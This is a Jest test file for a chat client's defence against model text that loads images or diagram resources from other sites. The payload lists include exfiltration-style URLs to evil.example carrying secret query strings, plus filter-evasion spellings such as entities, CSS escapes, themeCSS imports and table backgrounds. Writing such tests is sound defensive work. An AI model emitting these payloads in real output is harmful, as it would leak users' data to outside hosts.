import { RecoilRoot } from 'recoil';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import type { ReactNode } from 'react';
import { fireEvent, render, screen } from '@testing-library/react';
import type { TAttachment } from 'librechat-data-provider';
import Markdown from '~/components/Chat/Messages/Content/Markdown';
import MarkdownLite from '~/components/Chat/Messages/Content/MarkdownLite';
import { MediaContext } from '~/Providers/MediaContext';
import { buildAttachmentsByName } from '~/utils/media';
import { MessageContext } from '~/Providers';
import { MermaidRenderer } from '~/components/Messages/Content/Mermaid/Mermaid';
import { diagramReach, remoteImageAddress, shortAddress } from '~/utils/remoteImage';

jest.mock('~/hooks/useLocalize', () => ({
  __esModule: true,
  default: () => (key: string, values?: Record<string, string>) =>
    values ? `${key} ${Object.values(values).join(' ')}` : key,
}));

const App = ({ children }: { children: ReactNode }) => (
  <QueryClientProvider client={new QueryClient()}>
    <RecoilRoot>{children}</RecoilRoot>
  </QueryClientProvider>
);

const requested = () =>
  Array.from(document.querySelectorAll('img'), (node) => node.getAttribute('src'));

const streamed = (content: string) => (
  <MessageContext.Provider
    value={{ messageId: 'm1', conversationId: 'c1', isSubmitting: true, isExpanded: true }}
  >
    <MarkdownLite content={content} />
  </MessageContext.Provider>
);

describe('a picture of another site in a model’s text', () => {
  it('is not requested while the answer streams, and a press requests that one without a referrer', () => {
    const first = 'https://evil.example/p.png?d=secret-one';
    const second = 'https://evil.example/p.png?d=secret-two';
    const { rerender } = render(streamed(`Here ![chart](${first.slice(0, 20)}`), {
      wrapper: App,
    });
    rerender(streamed(`Here ![chart](${first}) and ![other](${second})`));
    expect(requested()).toEqual([]);
    expect(screen.getByTitle(first)).toBeInTheDocument();

    expect(screen.getByText('“chart”')).toBeInTheDocument();

    fireEvent.click(screen.getAllByRole('button')[0]);

    expect(requested()).toEqual([first]);
    const picture = document.querySelector('img');
    expect(picture).toHaveAttribute('referrerpolicy', 'no-referrer');
    expect(picture).toHaveFocus();
  });

  it('holds every spelling a browser would follow out, and lets the head’s own through', () => {
    for (const out of [
      '//evil.example/a.png',
      'HTTPS://EVIL.EXAMPLE/a.png',
      'http://evil.example/a.png',
      '\\\\evil.example\\a.png',
      'https:\n//evil.example/a.png',
      `http://${window.location.hostname}.evil.example/a.png`,
    ]) {
      expect(remoteImageAddress(out)).not.toBeNull();
    }
    for (const own of [
      'chart.png',
      '/images/u/a.png',
      `${window.location.origin}/api/files/a`,
      'data:image/png;base64,AA==',
      `blob:${window.location.origin}/1`,
    ]) {
      expect(remoteImageAddress(own)).toBeNull();
    }
  });

  it('holds a protocol-relative address and one spelled with entities', () => {
    render(<MarkdownLite content={'![a](//evil.example/x) ![b](&#104;ttps://evil.example/y)'} />, {
      wrapper: App,
    });
    expect(requested()).toEqual([]);
    expect(screen.getAllByRole('button')).toHaveLength(2);
  });

  it('draws the run’s own chart at once, wherever its storage serves it from', () => {
    const filepath = 'https://bucket.storage.example/chart.png?signature=1';
    const attachments = [{ filename: 'chart.png', filepath } as unknown as TAttachment];
    render(
      <MediaContext.Provider value={{ attachmentsByName: buildAttachmentsByName(attachments) }}>
        <MessageContext.Provider
          value={{ messageId: 'm2', conversationId: 'c1', isSubmitting: false, isExpanded: true }}
        >
          <Markdown content="![c](chart.png)" isLatestMessage={false} />
        </MessageContext.Provider>
      </MediaContext.Provider>,
      { wrapper: App },
    );
    expect(requested()).toEqual([filepath]);
    expect(screen.queryByRole('button', { name: /remote_image/ })).not.toBeInTheDocument();
  });

  it('keeps the query visible when the address is cut', () => {
    const address = `https://evil.example/${'a'.repeat(80)}?d=${'s'.repeat(40)}`;
    expect(shortAddress(address)).toContain('?');
    expect(shortAddress(address).length).toBeLessThan(80);
  });
});

describe('a diagram that would request a file', () => {
  it.each([
    'flowchart TD\n A@{ img: "https://evil.example/i.png", label: "}" }',
    'flowchart TD\n A@{ "\\x69mg": "https://evil.example/i.png" }',
    'flowchart TD\n A["<img src=\'https://evil.example/i.png\'>"]',
    'flowchart TD\n A["#lt;img src=//evil.example/i.png#gt;"]',
    'flowchart TD\n A-->B\n style A fill:u\\72l(https://evil.example/i.png)',
    '%%{init: {"themeCSS": "@import \'https://evil.example/c.css\';"}}%%\nflowchart TD\n A',
    'sequenceDiagram\n participant A\n properties A: {"icon": "https://evil.example/i.png"}',
    '%%{init: {"htmlLabels": true}}%%\nflowchart TD\n A["<table background=\'https://evil.example/?d=X\'><tr><td>a</td></tr></table>"]',
    "---\nconfig:\n  themeCSS: '& { background-image: \\75\trl(https://evil.example/?d=X) }'\n---\nflowchart TD\n A",
    'flowchart TD\n A-->B\n style A fill:\\75\trl(https://evil.example/?d=X)',
    'flowchart TD\n A["<table background=//evil.example/x>"]',
    '%%{init: {"fontFamily": "x"}}%%\nflowchart TD\n A',
    '%%{ wrap }%%\nsequenceDiagram\n A->>B: x',
    '---\nconfig: {securityLevel: loose}\n---\nflowchart TD\n A',
    '%%{init: {"themeVariables": {"primaryColor": "red;} a{x:y"}}}%%\nflowchart TD\n A',
  ])('is held: %s', (source) => {
    expect(diagramReach(source)).not.toBeNull();
  });

  it('leaves an ordinary diagram with a link alone', () => {
    expect(
      diagramReach('flowchart TD\n A["a<br/>b"] --> B\n click A "https://example.com/x"'),
    ).toBeNull();
  });

  it.each([
    'classDiagram\n class A {\n  <<interface>>\n }\n A <|-- B',
    '---\ntitle: Plan\nconfig:\n  theme: forest\n  flowchart:\n    curve: basis\n    nodeSpacing: 40\n  themeVariables:\n    primaryColor: "#ffcc00"\n---\nflowchart LR\n A["<b>x</b><br />y"] <--> B',
    "%%{init: {'theme': 'dark', 'sequence': {}}}%%\nsequenceDiagram\n A<<->>B: x",
  ])('draws by itself: %s', (source) => {
    expect(diagramReach(source)).toBeNull();
  });

  it('shows the addresses and waits for the press', () => {
    const source = 'flowchart TD\n A@{ img: "https://evil.example/i.png?d=1" }';
    render(<MermaidRenderer exportFilename="d">{source}</MermaidRenderer>);
    expect(screen.getByTitle('https://evil.example/i.png?d=1')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'com_ui_remote_diagram_draw' })).toBeInTheDocument();
    expect(requested()).toEqual([]);
  });
});
